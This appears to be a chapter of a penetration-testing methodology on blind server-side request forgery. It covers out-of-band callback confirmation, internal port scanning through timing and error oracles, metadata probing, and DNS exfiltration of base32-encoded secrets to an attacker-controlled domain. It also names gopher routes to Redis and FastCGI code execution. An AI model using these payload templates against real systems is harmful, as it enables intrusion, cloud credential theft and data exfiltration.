# Blind SSRF & Out-of-Band Techniques

When the response never comes back in-band, you win with **side channels**: an out-of-band
callback to confirm the fetch, then oracles (timing, status, error, DNS) to read the
internal network one bit at a time, then protocol smuggling (`06`) to act on what you
find. Blind SSRF is routinely critical — blind + gopher + internal Redis = RCE; blind +
metadata reach = cloud ATO.

---

## 1. Confirm the fetch (OAST)

Point the sink at a collaborator/interactsh host with a **unique subdomain per injection
point** so a hit identifies the exact field.
```
http://‹uniqueid›.‹your-collab›/‹vector-tag›
```
Watch for two independent signals:
- **DNS lookup** of `‹uniqueid›.‹your-collab›` → the server **resolved** your host. ★ This
  alone confirms SSRF even if no HTTP arrives (egress firewall blocked the connection, or
  the client only does a DNS prefetch). It also means **DNS-based exfil** is available even
  when HTTP egress is closed.
- **HTTP request** to your host → full egress; now you can do redirect-based internal
  reads, metadata via redirect, etc.

Tools: Burp **Collaborator**, **interactsh** (`interactsh-client`), or your own
authoritative DNS + logging web server. Record the **source IP** of the callback — it's
the target's egress/NAT address and sometimes reveals cloud/provider.

⚑ A reflected URL in a `500` error is **not** proof — the app may just echo input without
fetching. Require the actual DNS/HTTP callback before you call it SSRF.

## 2. Map egress reachability

Probe three destinations separately to understand where the server can go:
| Probe | If it hits | Meaning |
|---|---|---|
| `http://‹id›.‹your-collab›/` | DNS+HTTP | full internet egress → easiest exploitation |
| `http://‹id›.‹your-collab›/` | DNS only | resolves but egress-filtered → DNS exfil + internal-only targets |
| `http://169.254.169.254/` | timing/status differs from dead IP | metadata reachable |
| `http://10.0.0.1/` / internal host | timing/status differs | internal network reachable |

## 3. Internal port scanning

Turn the server into a scanner using an oracle.

**Timing oracle.** Measure request duration per port; calibrate on a known host first.
```
open   port → connection accepts, then your request hangs/slow-errors (often SLOW)
closed port → immediate RST (FAST)
filtered    → full connect timeout (VERY SLOW)
```
- Send several samples per port; compare medians. Pin low concurrency.
- Separate the phases: DNS lookup time vs TCP connect time vs full-response time — one of
  them is your cleanest signal depending on the client.

**Status/error-differential oracle.** When responses differ by reachability:
```
200/302/401/403  → something is listening and speaks HTTP
500 "connection refused" / distinct error text → closed
timeout error    → filtered / no host
```
Bucket `http://10.0.0.0–255:‹port›/` by status/error to sweep a /24. Then sweep common
ports on live hosts: `22,80,443,3306,5432,6379,8080,8443,9000,9200,2375,10250,2379,25,
11211,27017,5984,15672,8500`.

**What to do with open ports:** fingerprint (banner via `dict://`, path probes), then hit
the service directly (`http://`) or smuggle its protocol (`gopher://`, `06`).

## 4. Semi-blind read channels (turn blind into readable)

- **Error-message leak:** coax the app into embedding the internal response in an error.
  A URL→image/JSON/parser sink fed an HTML page often errors with a quoted snippet
  (`Expected PNG, got '<!doctype html><html><head><title>Internal Admin...'`). ★ This
  converts blind to partial read for free.
- **Response-length / render oracle:** URL→PDF/thumbnail/preview that only renders when
  the fetch succeeds; output **size/presence** is a boolean (`01` §3).
- **Field-extraction oracle:** the app pulls a single field (title, OpenGraph tag, image
  width/height) — host a resource whose field *encodes the leaked data*: proxy the
  internal response into your page's `<title>`, or map one bit to image dimensions, and
  read it from the preview the app renders.
- **Redirect-to-read:** if the client follows redirects, 302 it to the internal target and
  let the *allowed* preview surface show the internal content.

## 5. DNS-based exfiltration (when HTTP egress is closed)

If only DNS leaves the network, encode data into DNS labels to your authoritative server.
- Via **XXE parameter entities** (SSRF through XML, `02` §6): fetch an external DTD that
  builds `http://‹exfil-data›.‹your-collab›/`.
- Via **gopher/CRLF** into a resolver-triggering service.
- Chunk and base32/hex-encode the secret (labels ≤63 bytes, case-insensitive) and
  reassemble from your DNS query logs.
```
‹base32(secret-chunk-1)›.‹base32(chunk-2)›.‹your-collab›
```

## 6. Boolean/conditional oracles (blind read, 1 bit at a time)

When you have any observable difference (timing, status, render, error) tied to a
condition, build a boolean and automate:
```
reachable? internal-host:port responds   → yes/no per host → network map
content?   internal page contains 'admin' → (only if some differential depends on body — rarer in pure SSRF)
```
Most pure-SSRF oracles are reachability-level (host/port up?), not content-level — for
content you usually need a semi-blind read (§4) or in-band. Prioritize finding a §4
channel before grinding boolean reachability.

## 7. Blind-via-protocol (the real payoff)

Blind SSRF that *can't* read responses can still **change state** on fire-and-forget
services (`06`): gopher→Redis (cron/SSH-key/web-shell/`SLAVEOF` module RCE),
gopher→FastCGI (PHP RCE), gopher→SMTP (send mail), gopher→DB writes. You don't need to
read the reply — the side effect is the exploit. Confirm it out-of-band (a key you can
reach appears; a mail lands in your OOB mailbox; a reverse shell calls back to your host).

---

## Blind SSRF checklist

1. OAST canary with a unique subdomain → confirm DNS and/or HTTP.
2. Classify egress (internet / DNS-only / internal-only / metadata-only).
3. Try metadata by redirect (if header/method needed) → cloud creds (`04`).
4. Port-scan the internal range with a timing/status oracle; fingerprint live services.
5. Hunt a semi-blind read channel (error leak, render/size, field extraction).
6. For each reachable fire-and-forget service, smuggle its protocol for state change/RCE
   (`06`).
7. Escalate + document (`08`), confirming every side effect out-of-band on your own infra.
